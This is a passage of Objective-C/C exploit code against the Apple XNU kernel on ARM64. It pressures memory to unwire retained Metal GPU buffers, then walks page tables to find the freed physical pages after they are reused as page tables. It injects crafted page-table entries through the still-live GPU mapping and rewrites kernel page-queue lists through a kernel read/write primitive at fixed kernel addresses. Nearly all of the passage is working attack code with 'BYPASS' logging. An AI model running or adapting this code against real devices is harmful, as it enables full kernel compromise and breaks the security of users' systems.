                               id<MTLBuffer> dst, NSUInteger dstOffset,
                               NSUInteger length, uint64_t *elapsedNs) {
    NSString *result = nil;
    @autoreleasepool {
        result = GPUCopy(queue, src, srcOffset, dst, dstOffset, length, elapsedNs);
    }
    return result;
}

static void TestUnwiredGPUAccess(const char *tag, id<MTLCommandQueue> queue,
                                 id<MTLBuffer> buf, id<MTLBuffer> readback,
                                 id<MTLBuffer> writer, uint64_t canary,
                                 uint64_t alias, size_t trackLen, size_t pageSize) {
    NSString *rerr = GPUCopyPooled(queue, buf, 0, readback, 0, trackLen, NULL);
    uint64_t first = 0;
    if (!rerr) first = ((const uint64_t *)readback.contents)[0];
    BypassLog([NSString stringWithFormat:
        @"BYPASS UWTEST tag=%s op=READ err=%@ first=0x%llx expect=0x%llx match=%d",
        tag, rerr ?: @"none", first, canary, first == canary ? 1 : 0]);

    uint64_t *w = (uint64_t *)writer.contents;
    for (size_t i = 0; i < pageSize / 8; ++i) w[i] = 0xFEEDFACE11110000ULL;
    NSString *werr = GPUCopyPooled(queue, writer, 0, buf, 0, pageSize, NULL);
    uint64_t aw = 0;
    KReadU64(alias, &aw);
    BypassLog([NSString stringWithFormat:
        @"BYPASS UWTEST tag=%s op=WRITE err=%@ alias=0x%llx expect=0xfeedface11110000 match=%d",
        tag, werr ?: @"none", aw, aw == 0xFEEDFACE11110000ULL ? 1 : 0]);

    for (size_t i = 0; i < pageSize / 8; ++i) w[i] = canary;
    NSString *cerr = GPUCopyPooled(queue, writer, 0, buf, 0, pageSize, NULL);
    uint64_t aw2 = 0;
    KReadU64(alias, &aw2);
    BypassLog([NSString stringWithFormat:
        @"BYPASS UWTEST tag=%s op=RESTORE err=%@ alias=0x%llx restored=%d",
        tag, cerr ?: @"none", aw2, aw2 == canary ? 1 : 0]);
}

typedef struct {
    const char *name;
    uint8_t *base;
    uint32_t seed;
    uint64_t canary;
    BOOL havePT;
    uint64_t pa;
    uint64_t alias;
    int madv;          // 0 none, 1 DONTNEED, 2 FREE
    BOOL retain;       // buffer retained in keep array
    BOOL tested;
    BOOL aliasLogged;
    BOOL ptTested;
    BOOL haveState;
    int lastQs;
    int lastWire;
} UnwireTrack;

static int CountPTLooks(const uint8_t *buf, size_t pageSize, uint64_t *sample) {
    int n = 0;
    if (sample) *sample = 0;
    for (size_t off = 0; off + 8 <= pageSize; off += 8) {
        uint64_t e = 0;
        memcpy(&e, buf + off, 8);
        if ((e & 3ULL) != 3ULL) continue;
        if ((e & 0x400ULL) == 0) continue;             // AF
        uint64_t pa = e & 0x0000ffffffffc000ULL;
        if (pa < 0x10000000000ULL || pa > 0x30000000000ULL) continue;
        if (n == 0 && sample) *sample = e;
        ++n;
    }
    return n;
}

static void RunUnwireExperiment(id<MTLDevice> device, id<MTLCommandQueue> queue) {
    const size_t pageSize = (size_t)vm_page_size;
    const size_t trackPages = 16;
    const size_t trackLen = trackPages * pageSize;
    BypassLog(@"BYPASS UW BEGIN");
    LogVMStats("UW_START");
    ResolveVMGlobals();
    for (int i = 0; i < 5; ++i) gUnwireDealloc[i] = 0;

    const char *names[5] = { "keepNone", "keepDont", "keepFree", "relFree", "relNone" };
    const uint32_t seeds[5] = { 15, 14, 13, 12, 11 };
    const int madvModes[5] = { 0, 1, 2, 2, 0 };
    const BOOL retainModes[5] = { YES, YES, YES, NO, NO };
    UnwireTrack tr[5];
    memset(tr, 0, sizeof(tr));
    for (int i = 0; i < 5; ++i) {
        tr[i].name = names[i];
        tr[i].seed = seeds[i];
        tr[i].canary = RegionCanary(0);
        tr[i].madv = madvModes[i];
        tr[i].retain = retainModes[i];
        tr[i].base = mmap(NULL, trackLen, PROT_READ | PROT_WRITE,
                          MAP_PRIVATE | MAP_ANON, -1, 0);
        if (tr[i].base == MAP_FAILED) {
            BypassLog([NSString stringWithFormat:
                @"BYPASS UW mmap failed name=%s errno=%d", names[i], errno]);
            return;
        }
        FillRegionCanary(tr[i].base, trackLen, seeds[i]);
    }

    id<MTLBuffer> readback = [device newBufferWithLength:trackLen
                                                 options:MTLResourceStorageModeShared];
    id<MTLBuffer> writer = [device newBufferWithLength:pageSize
                                               options:MTLResourceStorageModeShared];
    if (!readback || !writer) {
        BypassLog(@"BYPASS UW scratch alloc failed");
        return;
    }
    NSMutableArray *keep = [NSMutableArray arrayWithCapacity:5];
    for (int i = 0; i < 5; ++i) {
        const int idx = i;
        id<MTLBuffer> b = [device newBufferWithBytesNoCopy:tr[i].base
                                                    length:trackLen
                                                   options:MTLResourceStorageModeShared
                                               deallocator:^(void *bytes, NSUInteger length) {
            __sync_fetch_and_add(&gUnwireDealloc[idx], 1);
        }];
        if (!b) {
            BypassLog([NSString stringWithFormat:
                @"BYPASS UW buffer alloc failed name=%s", names[i]]);
            return;
        }
        [keep addObject:b];
    }
    LogVMStats("UW_AFTER_WRAP");

    for (int i = 0; i < 5; ++i) {
        @autoreleasepool {
            id<MTLBuffer> b = [keep objectAtIndex:i];
            NSString *rerr = GPUCopyPooled(queue, b, 0, readback, 0, trackLen, NULL);
            uint64_t first = rerr ? 0 : ((const uint64_t *)readback.contents)[0];
            NSString *werr = nil;
            if (!rerr) {
                uint64_t *w = (uint64_t *)writer.contents;
                for (size_t j = 0; j < pageSize / 8; ++j) w[j] = 0xFEEDFACE11110000ULL;
                werr = GPUCopyPooled(queue, writer, 0, b, 0, pageSize, NULL);
            }
            BypassLog([NSString stringWithFormat:
                @"BYPASS UW VALIDATE name=%s readErr=%@ readMatch=%d writeErr=%@ cpuFirst=0x%llx",
                names[i], rerr ?: @"none", first == tr[i].canary ? 1 : 0,
                werr ?: @"none", ((const uint64_t *)tr[i].base)[0]]);
        }
    }
    for (int i = 0; i < 5; ++i) FillRegionCanary(tr[i].base, trackLen, seeds[i]);

    for (int i = 0; i < 5; ++i) {
        BypassPteWalk w = WalkUserVA((uint64_t)tr[i].base);
        if (!w.ok) {
            BypassLog([NSString stringWithFormat:
                @"BYPASS UW PT name=%s walk=FAIL", names[i]]);
            continue;
        }
        tr[i].havePT = YES;
        tr[i].pa = w.pa;
        tr[i].alias = w.alias;
        BypassLog([NSString stringWithFormat:
            @"BYPASS UW PT name=%s va=0x%llx leaf=0x%llx [%s] pa=0x%llx alias=0x%llx",
            names[i], (uint64_t)tr[i].base, w.leaf,
            PteFlagsString(w.leaf).UTF8String, tr[i].pa, tr[i].alias]);
        LogUWirePage("WRAP", names[i], tr[i].pa);
        tr[i].lastQs = 14; tr[i].lastWire = 1; tr[i].haveState = YES;
    }

    for (int i = 0; i < 5; ++i) {
        if (tr[i].madv == 0) continue;
        int rc = madvise(tr[i].base, trackLen,
                         tr[i].madv == 1 ? MADV_DONTNEED : MADV_FREE);
        int er = errno;
        BypassLog([NSString stringWithFormat:
            @"BYPASS UW MADV name=%s op=%s rc=%d errno=%d",
            names[i], tr[i].madv == 1 ? "DONTNEED" : "FREE", rc, er]);
    }
    for (int i = 0; i < 5; ++i) LogUWirePage("AFTER_MADV", names[i], tr[i].pa);

    for (int i = 0; i < 5; ++i) munmap(tr[i].base, trackLen);
    for (int i = 0; i < 5; ++i) LogUWirePage("AFTER_MUNMAP", names[i], tr[i].pa);

    // Explicitly release relFree (index 3) and relNone (index 4).
    @autoreleasepool {
        [keep replaceObjectAtIndex:3 withObject:[NSNull null]];
        [keep replaceObjectAtIndex:4 withObject:[NSNull null]];
    }
    usleep(300000);
    BypassLog([NSString stringWithFormat:
        @"BYPASS UW DEALLOC after_release relFree=%d relNone=%d keep=%d/%d/%d",
        gUnwireDealloc[3], gUnwireDealloc[4],
        gUnwireDealloc[0], gUnwireDealloc[1], gUnwireDealloc[2]]);
    for (int i = 3; i < 5; ++i) LogUWirePage("AFTER_REL", names[i], tr[i].pa);

    const size_t chunkSize = (size_t)64ULL << 20;
    const size_t chunkPages = chunkSize / pageSize;
    uint8_t *chunks[40] = {0};
    int chunkCount = 0;
    const int maxChunks = 32;
    int reusedAny = 0;

    for (int c = 0; c < maxChunks; ++c) {
        uint8_t *chunk = mmap(NULL, chunkSize, PROT_READ | PROT_WRITE,
                              MAP_PRIVATE | MAP_ANON, -1, 0);
        if (chunk == MAP_FAILED) {
            BypassLog([NSString stringWithFormat:
                @"BYPASS UW CHUNK mmap stopped c=%d errno=%d", c, errno]);
            break;
        }
        chunks[chunkCount++] = chunk;
        for (size_t p = 0; p < chunkPages; ++p) {
            uint64_t *pq = (uint64_t *)(chunk + p * pageSize);
            pq[0] = 0xD000000000000000ULL | ((uint64_t)c << 32) | (uint64_t)p;
        }

        for (int t = 0; t < 5; ++t) {
            if (!tr[t].havePT) continue;
            BypassVMPage v = ReadVMPage(tr[t].pa);
            if (!v.ok) continue;
            uint16_t wire = 0;
            memcpy(&wire, v.raw + 0x28, 2);
            uint8_t qs = v.raw[0x2a] & 0x0f;
            if (!tr[t].haveState || qs != tr[t].lastQs || wire != tr[t].lastWire) {
                BypassLog([NSString stringWithFormat:
                    @"BYPASS UW CHANGE name=%s chunk=%d mb=%d qs=%d->%u wire=%d->%u",
                    tr[t].name, c, (c + 1) * 64, tr[t].lastQs, qs,
                    tr[t].lastWire, wire]);
                LogUWirePage("CHANGE", tr[t].name, tr[t].pa);
                tr[t].lastQs = qs; tr[t].lastWire = wire; tr[t].haveState = YES;
            }
            uint64_t aw = 0;
            KReadU64(tr[t].alias, &aw);
            if (!tr[t].aliasLogged && aw != tr[t].canary) {
                tr[t].aliasLogged = YES;
                BypassLog([NSString stringWithFormat:
                    @"BYPASS UW ALIAS name=%s chunk=%d mb=%d word=0x%llx chunkIdx=%llu page=%llu",
                    tr[t].name, c, (c + 1) * 64, aw,
                    (unsigned long long)((aw >> 32) & 0xffff),
                    (unsigned long long)(aw & 0xffffffffULL)]);
            }
            if (tr[t].retain && !tr[t].tested && wire == 0 && qs != 14 &&
                aw == tr[t].canary) {
                tr[t].tested = YES;
                @autoreleasepool {
                    id<MTLBuffer> b = [keep objectAtIndex:t];
                    TestUnwiredGPUAccess(tr[t].name, queue, b, readback, writer,
                                         tr[t].canary, tr[t].alias, trackLen, pageSize);
                }
            }
            if (tr[t].retain && !tr[t].ptTested &&
                (qs == 2 || qs == 3 || qs == 11 || aw != tr[t].canary)) {
                uint8_t *pbuf = malloc(pageSize);
                if (pbuf && KReadBytes(tr[t].alias, pbuf, pageSize)) {
                    uint64_t sample = 0;
                    int looks = CountPTLooks(pbuf, pageSize, &sample);
                    if (looks > 64) {
                        tr[t].ptTested = YES;
                        BypassLog([NSString stringWithFormat:
                            @"BYPASS UW PT_LIKE name=%s chunk=%d mb=%d qs=%u wire=%u looks=%d sample=0x%llx",
                            tr[t].name, c, (c + 1) * 64, qs, wire, looks, sample]);
                        uint64_t foundVA = 0, ptIndex = 0, ptOrig = 0;
                        for (int ci = chunkCount - 1; ci >= 0 && !foundVA; --ci) {
                            for (int half = 0; half < 2 && !foundVA; ++half) {
                                uint64_t va = (uint64_t)(chunks[ci] + (size_t)half * (32ULL << 20));
                                BypassPteWalk ww = WalkUserVA(va);
                                uint64_t tbl = ww.entries[1] & 0x0000ffffffffc000ULL;
                                if (ww.ok && tbl == tr[t].pa) {
                                    foundVA = va;
                                    ptIndex = (va >> 14) & 0x7ffULL;
                                    memcpy(&ptOrig, pbuf + ptIndex * 8, 8);
                                }
                            }
                        }
                        if (foundVA) {
                            uint64_t injected = ptOrig & ~kArmPteAF;
                            uint8_t *craft = malloc(pageSize);
                            if (craft) {
                                memcpy(craft, pbuf, pageSize);
                                memcpy(craft + ptIndex * 8, &injected, 8);
                                memcpy(writer.contents, craft, pageSize);
                                @autoreleasepool {
                                    id<MTLBuffer> b = [keep objectAtIndex:t];
                                    NSString *werr = GPUCopyPooled(queue, writer, 0, b, 0, pageSize, NULL);
                                    uint64_t after = 0;
                                    KReadU64(tr[t].alias + ptIndex * 8, &after);
                                    BypassLog([NSString stringWithFormat:
                                        @"BYPASS UW PT_WRITE_TEST name=%s va=0x%llx idx=%llu orig=0x%llx injected=0x%llx after=0x%llx err=%@ landed=%d",
                                        tr[t].name, foundVA, ptIndex, ptOrig, injected,
                                        after, werr ?: @"none", after == injected ? 1 : 0]);
                                    if (after == injected) {
                                        memcpy(writer.contents, pbuf, pageSize);
                                        NSString *rerr = GPUCopyPooled(queue, writer, 0, b, 0, pageSize, NULL);
                                        uint64_t restored = 0;
                                        KReadU64(tr[t].alias + ptIndex * 8, &restored);
                                        BypassLog([NSString stringWithFormat:
                                            @"BYPASS UW PT_WRITE_RESTORE name=%s err=%@ restored=%d",
                                            tr[t].name, rerr ?: @"none", restored == ptOrig ? 1 : 0]);
                                    }
                                }
                                free(craft);
                            }
                        } else {
                            BypassLog([NSString stringWithFormat:
                                @"BYPASS UW PT_LIKE_NOT_OURS name=%s", tr[t].name]);
                        }
                    }
                }
                if (pbuf) free(pbuf);
            }
            if (aw != tr[t].canary) reusedAny = 1;
        }

        if ((c % 2) == 1 || c >= 16) {
            vm_statistics64_data_t st;
            memset(&st, 0, sizeof(st));
            mach_msg_type_number_t cnt = HOST_VM_INFO64_COUNT;
            uint32_t freeCount = 0;
            if (host_statistics64(mach_host_self(), HOST_VM_INFO64,
                                  (host_info64_t)&st, &cnt) == KERN_SUCCESS) {
                freeCount = st.free_count;
            }
            BypassLog([NSString stringWithFormat:
                @"BYPASS UW CHUNK c=%d mb=%d free=%u comp=%u qs=[%d,%d,%d,%d,%d] wire=[%d,%d,%d,%d,%d]",
                c, (c + 1) * 64, freeCount, st.compressor_page_count,
                tr[0].lastQs, tr[1].lastQs, tr[2].lastQs, tr[3].lastQs, tr[4].lastQs,
                tr[0].lastWire, tr[1].lastWire, tr[2].lastWire, tr[3].lastWire, tr[4].lastWire]);
        }
        if (c >= 12) {
            vm_statistics64_data_t st;
            memset(&st, 0, sizeof(st));
            mach_msg_type_number_t cnt = HOST_VM_INFO64_COUNT;
            uint32_t freeCount = 0;
            if (host_statistics64(mach_host_self(), HOST_VM_INFO64,
                                  (host_info64_t)&st, &cnt) == KERN_SUCCESS) {
                freeCount = st.free_count;
            }
            if (freeCount < 4000) usleep(200000);
        }
    }

    LogVMStats("UW_END");
    BypassLog([NSString stringWithFormat:
        @"BYPASS UW DEALLOC end keep=%d/%d/%d rel=%d/%d",
        gUnwireDealloc[0], gUnwireDealloc[1], gUnwireDealloc[2],
        gUnwireDealloc[3], gUnwireDealloc[4]]);
    for (int i = 0; i < 5; ++i) LogUWirePage("END", names[i], tr[i].pa);
    BypassLog([NSString stringWithFormat:
        @"BYPASS UW DONE chunks=%d reusedAny=%d dealloc=[%d,%d,%d,%d,%d]",
        chunkCount, reusedAny, gUnwireDealloc[0], gUnwireDealloc[1],
        gUnwireDealloc[2], gUnwireDealloc[3], gUnwireDealloc[4]]);
}

// ---------------------------------------------------------------------------
// Run 190: retained GPU buffers get unwired under pressure, then their
// physical pages are pushed through sparse leaf page-table allocation and
// written through the still-live GPU mapping.
// ---------------------------------------------------------------------------

#define UPT_NBUF 8
#define UPT_NPAGES 32

typedef struct {
    id<MTLBuffer> buf;
    uint8_t *base;
    BOOL metalOwned;
    uint32_t seed;
    uint64_t canary[UPT_NPAGES];
    uint64_t pa[UPT_NPAGES];
    uint64_t alias[UPT_NPAGES];
    BOOL havePT[UPT_NPAGES];
    BOOL managed[UPT_NPAGES];
    BOOL haveState[UPT_NPAGES];
    int lastQs[UPT_NPAGES];
    int lastWire[UPT_NPAGES];
    uint64_t lastWord[UPT_NPAGES];
    BOOL aliasAnnounced[UPT_NPAGES];
    BOOL ptFound;
    int ptPage;
    BOOL reuseTested;
} UPTBuf;

typedef struct {
    uint64_t markerPA;
    uint64_t selfPA;
    uint64_t minPA;
    uint64_t maxPA;
    uint32_t stop;
    uint32_t iters;
    uint32_t ready;
    uint32_t delayIters;
    uint32_t targetOnly;
    uint32_t targetIndex;
    uint32_t targetBuf;
    uint32_t go;
} UPTSprayParams;

typedef struct {
    UPTBuf *bufs;
    int nbuf;
    uint8_t **chunks;
    int chunkCount;
    size_t chunkPages;
    uint64_t churnBase;
    uint64_t churnSize;
    uint64_t churnFaultedBlocks;
    id<MTLCommandQueue> queue;
    id<MTLBuffer> readback;
    id<MTLBuffer> writer;
    uint8_t *selftestBase;
    id<MTLBuffer> selftestBuf;
    BOOL selftestActive;
    id<MTLComputePipelineState> sprayPSO;
    id<MTLBuffer> sprayParams;
    id<MTLBuffer> sprayHits;
    id<MTLBuffer> sprayDataWords;
    size_t pageSize;
    int dataLandings;
    int chunkLandings;
    BOOL ptLanded;
    BOOL ptWriteLanded;
    int ptBuf;
    int ptPage;
    uint64_t ptVA;
    uint64_t ptOrig;
    BOOL reuseTested;
    uint64_t markerPA;
    uint64_t markerMagic;
    uint8_t *markerBase;
    int sharedFd;
    uint8_t *sharedBase;
    BOOL markerValid;
    BOOL pteInjected;
    BOOL userProof;
    int injectBuf;
    int injectPage;
    uint64_t injectPTE;
    uint64_t injectVA;
    BOOL postHocLanded;
    int gpuDataLandings;
} UPTEnv;

static volatile int gUPTNoRetainRefs = 0;
static volatile int gUPTDealloc;
static id<MTLSharedEvent> gUPTWaitEvent;
static uint64_t gUPTWaitVal = 1;
static volatile uint32_t gUPTIdleGpuInject = 1;
static volatile uint32_t gUPTSprayTargetOnly = 0;
static volatile uint32_t gUPTSprayTargetIndex = 0;
static volatile uint32_t gUPTSprayTargetBuf = 0;
static volatile uint32_t gUPTSprayGo = 1;
static volatile uint64_t gUPTSpraySelfPA = 0;
static uint64_t gUPTInjPrepStartNs = 0;
static uint64_t gUPTInjWarmStartNs = 0;
static uint64_t gUPTInjWarmDoneNs = 0;
static uint64_t gUPTInjCritStartNs = 0;
static uint64_t gUPTInjReadDoneNs = 0;
static uint64_t gUPTInjFinalCheckNs = 0;
static uint64_t gUPTInjPublishDoneNs = 0;
static uint64_t gUPTInjX9Addr = 0;
static uint64_t gUPTInjFreeHeadAddr = 0;
static uint64_t gUPTInjMetaVA = 0;
static uint64_t gUPTInjFaultDoneNs = 0;
static uint64_t gUPTInjBSlot0Before = 0;
static uint64_t gUPTInjBHeadBefore = 0;
static uint64_t gUPTInjBX9 = 0;
static uint32_t gUPTInjBWorkerCpu = 0;
static uint32_t gUPTInjBMainCpu = 0;
static int gUPTInjRtKr = 0;
static uint64_t gUPTInjRtComp = 0;
static uint64_t gUPTInjArmUs = 0;
static const uint64_t kUPTMarkerMagic = 0x4D41524B45525041ULL;
static const uint64_t kUPTPAMask = 0x0000ffffffffc000ULL;

typedef struct {
    volatile int stop;
    volatile int allocMB;
    volatile int chunks;
    volatile int status;
} UPTChildCtrl;

static pid_t gUPTChildPid[2] = { -1, -1 };
static UPTChildCtrl *gUPTChildCtrl[2] = { NULL, NULL };

static void UPTStartPressureChild(int slot, int targetMB) {
    if (slot < 0 || slot >= 2 || gUPTChildPid[slot] > 0) return;
    UPTChildCtrl *ctrl = (UPTChildCtrl *)mmap(
        NULL, 16384, PROT_READ | PROT_WRITE, MAP_SHARED | MAP_ANON, -1, 0);
    if (ctrl == MAP_FAILED) {
        BypassLog([NSString stringWithFormat:
            @"BYPASS UPT CHILD_MMAP_FAIL slot=%d errno=%d", slot, errno]);
        return;
    }
    memset(ctrl, 0, 16384);
    pid_t pid = fork();
    if (pid < 0) {
        int er = errno;
        munmap(ctrl, 16384);
        BypassLog([NSString stringWithFormat:
            @"BYPASS UPT CHILD_FORK_FAIL slot=%d errno=%d", slot, er]);
        return;
    }
    if (pid == 0) {
        const size_t chunkSize = 32ULL << 20;
        const size_t pageSize = (size_t)vm_page_size;
        int maxChunks = (targetMB + 31) / 32;
        if (maxChunks < 1) maxChunks = 1;
        void **ptrs = (void **)mmap(NULL, (size_t)maxChunks * sizeof(void *),
                                    PROT_READ | PROT_WRITE,
                                    MAP_PRIVATE | MAP_ANON, -1, 0);
        if (ptrs == MAP_FAILED) {
            ctrl->status = 3;
            _exit(3);
        }
        int n = 0;
        while (n < maxChunks && !ctrl->stop) {
            void *p = mmap(NULL, chunkSize, PROT_READ | PROT_WRITE,
                           MAP_PRIVATE | MAP_ANON, -1, 0);
            if (p == MAP_FAILED) {
                ctrl->status = 2;
                break;
            }
            uint64_t v = 0x4348494C44000000ULL | (uint64_t)n;
            uint8_t *q = (uint8_t *)p;
            for (size_t off = 0; off < chunkSize; off += pageSize) {
                *(volatile uint64_t *)(q + off) = v;
            }
            ptrs[n++] = p;
            ctrl->chunks = n;
            ctrl->allocMB = n * 32;
            usleep(20000);
        }
        if (n >= maxChunks) ctrl->status = 1;
        while (!ctrl->stop) usleep(10000);
        _exit(0);
    }
    gUPTChildPid[slot] = pid;
    gUPTChildCtrl[slot] = ctrl;
    BypassLog([NSString stringWithFormat:
        @"BYPASS UPT CHILD_START slot=%d pid=%d targetMB=%d",
        slot, (int)pid, targetMB]);
}

static void UPTStopPressureChild(int slot) {
    if (slot < 0 || slot >= 2) return;
    if (gUPTChildCtrl[slot]) {
        gUPTChildCtrl[slot]->stop = 1;
        __sync_synchronize();
    }
    if (gUPTChildPid[slot] > 0) {
        kill(gUPTChildPid[slot], SIGKILL);
        int st = 0;
        waitpid(gUPTChildPid[slot], &st, 0);
    }
    if (gUPTChildCtrl[slot]) {
        munmap(gUPTChildCtrl[slot], 16384);
        gUPTChildCtrl[slot] = NULL;
    }
    gUPTChildPid[slot] = -1;
}

static BOOL UPTIsLeafPte(uint64_t e) {
    if ((e & 3ULL) != 3ULL) return NO;
    if ((e & kArmPteAF) == 0) return NO;
    uint64_t pa = e & 0x0000ffffffffc000ULL;
    return pa >= 0x10000000000ULL && pa <= 0x30000000000ULL;
}

static BOOL UPTManagedPA(uint64_t pa) {
    if (!gVM.valid || !pa) return NO;
    uint32_t pnum = (uint32_t)(pa >> 14);
    if (pnum < gVM.firstPnum) return NO;
    return (uint64_t)(pnum - gVM.firstPnum) < (uint64_t)gVM.count;
}

// A live user data leaf PTE. XNU sometimes leaves AF clear on these, so do
// not require AF here; instead require the user AP/nG/PXN/UXN shape.
static BOOL UPTLooksLikeLeafPte(uint64_t e) {
    if ((e & 3ULL) != 3ULL) return NO;
    if ((e & 0x40ULL) == 0 || (e & 0x80ULL) != 0) return NO;
    if ((e & 0x800ULL) == 0) return NO;
    if ((e & 0x0060000000000000ULL) != 0x0060000000000000ULL) return NO;
    return UPTManagedPA(e & kUPTPAMask);
}

static BOOL UPTIsMarkerPTE(UPTEnv *env, uint64_t pte) {
    if (!env->markerValid || !pte) return NO;
    if ((pte & 3ULL) != 3ULL) return NO;
    if ((pte & 0x40ULL) == 0 || (pte & 0x80ULL) != 0) return NO;
    if ((pte & 0x400ULL) == 0) return NO;
    if ((pte & 0x800ULL) == 0) return NO;
    if ((pte & 0x0060000000000000ULL) != 0x0060000000000000ULL) return NO;
    return (pte & kUPTPAMask) == (env->markerPA & kUPTPAMask);
}

static void UPTDumpVMPage(const char *tag, const char *name, uint64_t pa) {
    BypassVMPage v = ReadVMPage(pa);
    if (!v.ok) {
        BypassLog([NSString stringWithFormat:
            @"BYPASS UPT RAW tag=%s name=%s pa=0x%llx read=FAIL",
            tag, name, pa]);
        return;
    }
    uint64_t q[8];
    memcpy(q, v.raw, sizeof(q));
    uint16_t wire = 0;
    memcpy(&wire, v.raw + 0x28, 2);
    uint8_t qs = v.raw[0x2a];
    uint8_t fl = v.raw[0x2b];
    uint32_t flags = 0;
    memcpy(&flags, v.raw + 0x2c, 4);
    BypassLog([NSString stringWithFormat:
        @"BYPASS UPT RAW tag=%s name=%s pa=0x%llx idx=%u qs=%u sp=%u wire=%u fl=0x%x flags=0x%x "
        @"q0=0x%llx q1=0x%llx q2=0x%llx q3=0x%llx q4=0x%llx q5=0x%llx q6=0x%llx q7=0x%llx",
        tag, name, pa, v.index, qs & 0x0f, (qs >> 4) & 0x03, wire, fl, flags,
        q[0], q[1], q[2], q[3], q[4], q[5], q[6], q[7]]);
}

static uint64_t UPTQueueUnpack(uint32_t packed) {
    if (!packed) return 0;
    return (uint64_t)(0xffffffdc00000000ULL + ((uint64_t)packed << 6));
}

static uint32_t UPTQueuePack(uint64_t va) {
    return (uint32_t)((va - 0xffffffdc00000000ULL) >> 6);
}

static BOOL UPTQueueWrite32(uint64_t addr, uint32_t val) {
    uint64_t base = addr & ~7ULL;
    uint64_t q = 0;
    if (!KReadU64(base, &q)) return NO;
    if (addr & 4ULL) {
        q = (q & 0x00000000ffffffffULL) | ((uint64_t)val << 32);
    } else {
        q = (q & 0xffffffff00000000ULL) | (uint64_t)val;
    }
    return krw_kwrite64_exact(base, q) == KRWStatusOK;
}

static BOOL UPTQueueWrite64(uint64_t addr, uint64_t val) {
    return krw_kwrite64_exact(addr, val) == KRWStatusOK;
}

static BOOL UPTPageQueuePtrValid(uint32_t packed, uint64_t headVA) {
    uint64_t va = UPTQueueUnpack(packed);
    if (!va) return NO;
    if (va == headVA) return YES;
    if (!gVM.valid || !gVM.count) return NO;
    uint64_t end = gVM.pagesPtr + (uint64_t)gVM.count * 0x40ULL;
    return va >= gVM.pagesPtr && va < end &&
           ((va - gVM.pagesPtr) & 0x3fULL) == 0;
}

static BOOL UPTPageInactiveToHead(UPTEnv *env, int b, int k,
                                  const char *tag) {
    if (!env || !gVM.valid || b < 0 || b >= env->nbuf ||
        k < 0 || k >= UPT_NPAGES) return NO;
    UPTBuf *bb = &env->bufs[b];
    if (!bb->havePT[k] || !bb->managed[k]) return NO;
    uint32_t pn = (uint32_t)(bb->pa[k] >> 14);
    if (pn < gVM.firstPnum ||
        (uint64_t)(pn - gVM.firstPnum) >= (uint64_t)gVM.count) return NO;
    uint64_t metaVA = gVM.pagesPtr +
        (uint64_t)(pn - gVM.firstPnum) * 0x40ULL;
    uint64_t q0 = 0, st = 0;
    if (!KReadU64(metaVA, &q0) || !KReadU64(metaVA + 0x28ULL, &st)) {
        BypassLog([NSString stringWithFormat:
            @"BYPASS UPT QUEUE_MOVE tag=%s read_fail meta=0x%llx",
            tag, metaVA]);
        return NO;
    }
    int qs = (int)((st >> 16) & 0x0fULL);
    uint32_t pP = UPTQueuePack(metaVA);
    if (UPTQueueUnpack(pP) != metaVA) {
        BypassLog([NSString stringWithFormat:
            @"BYPASS UPT QUEUE_MOVE tag=%s pack_mismatch meta=0x%llx p=0x%x",
            tag, metaVA, pP]);
        return NO;
    }
    uint64_t headStatic = 0;
    if (qs == 11) headStatic = 0xfffffff00b774640ULL;
    else if (qs == 12) headStatic = 0xfffffff00b774680ULL;
    if (!headStatic) {
        BypassLog([NSString stringWithFormat:
            @"BYPASS UPT QUEUE_MOVE tag=%s bad_qs=%d meta=0x%llx st=0x%llx",
            tag, qs, metaVA, st]);
        return NO;
    }
    uint64_t headVA = headStatic + gSlide;
    uint32_t headP = UPTQueuePack(headVA);
    uint64_t headQ = 0;
    if (!KReadU64(headVA, &headQ)) {
        BypassLog([NSString stringWithFormat:
            @"BYPASS UPT QUEUE_MOVE tag=%s head_read_fail head=0x%llx",
            tag, headVA]);
        return NO;
    }
    uint32_t nextP = (uint32_t)(q0 & 0xffffffffULL);
    uint32_t prevP = (uint32_t)(q0 >> 32);
    uint32_t firstP = (uint32_t)(headQ & 0xffffffffULL);
    uint32_t lastP = (uint32_t)(headQ >> 32);
    BypassLog([NSString stringWithFormat:
        @"BYPASS UPT QUEUE_MOVE tag=%s begin qs=%d meta=0x%llx p=0x%x next=0x%x prev=0x%x head=0x%llx hp=0x%x hnext=0x%x hprev=0x%x",
        tag, qs, metaVA, pP, nextP, prevP, headVA, headP, firstP, lastP]);
    if (firstP == pP && prevP == headP) {
        BypassLog([NSString stringWithFormat:
            @"BYPASS UPT QUEUE_MOVE tag=%s already_head", tag]);
        return YES;
    }
    if (!UPTPageQueuePtrValid(nextP, headVA) ||
        !UPTPageQueuePtrValid(prevP, headVA)) {
        BypassLog([NSString stringWithFormat:
            @"BYPASS UPT QUEUE_MOVE tag=%s invalid_links next=0x%x prev=0x%x",
            tag, nextP, prevP]);
        return NO;
    }
    BOOL ok = YES;
    // 1) Unlink from current position.
    if (prevP == headP) {
        // Page is currently head; remove it from head.
        if (nextP == headP) {
            ok = UPTQueueWrite64(headVA,
                (uint64_t)headP | ((uint64_t)headP << 32));
        } else {
            uint64_t nextVA = UPTQueueUnpack(nextP);
            uint64_t nextQ = 0;
            if (!nextVA || !KReadU64(nextVA, &nextQ) ||
                (uint32_t)(nextQ >> 32) != pP) {
                BypassLog([NSString stringWithFormat:
                    @"BYPASS UPT QUEUE_MOVE tag=%s head_next_mismatch nextVA=0x%llx nextQ=0x%llx",
                    tag, nextVA, nextQ]);
                return NO;
            }
            BOOL a = UPTQueueWrite64(nextVA,
                (uint64_t)(uint32_t)(nextQ & 0xffffffffULL) |
                ((uint64_t)headP << 32));
            BOOL b = UPTQueueWrite32(headVA, nextP);
            ok = a && b;
        }
    } else {
        uint64_t prevVA = UPTQueueUnpack(prevP);
        uint64_t prevQ = 0;
        if (!prevVA || !KReadU64(prevVA, &prevQ) ||
            (uint32_t)(prevQ & 0xffffffffULL) != pP) {
            BypassLog([NSString stringWithFormat:
                @"BYPASS UPT QUEUE_MOVE tag=%s prev_mismatch prevVA=0x%llx prevQ=0x%llx",
                tag, prevVA, prevQ]);
            return NO;
        }
        BOOL a = UPTQueueWrite64(prevVA,
            (uint64_t)nextP |
            ((uint64_t)(uint32_t)(prevQ >> 32) << 32));
        BOOL b = YES;
        if (nextP == headP) {
            b = UPTQueueWrite32(headVA + 4ULL, prevP);
        } else {
            uint64_t nextVA = UPTQueueUnpack(nextP);
            uint64_t nextQ = 0;
            if (!nextVA || !KReadU64(nextVA, &nextQ) ||
                (uint32_t)(nextQ >> 32) != pP) {
                BypassLog([NSString stringWithFormat:
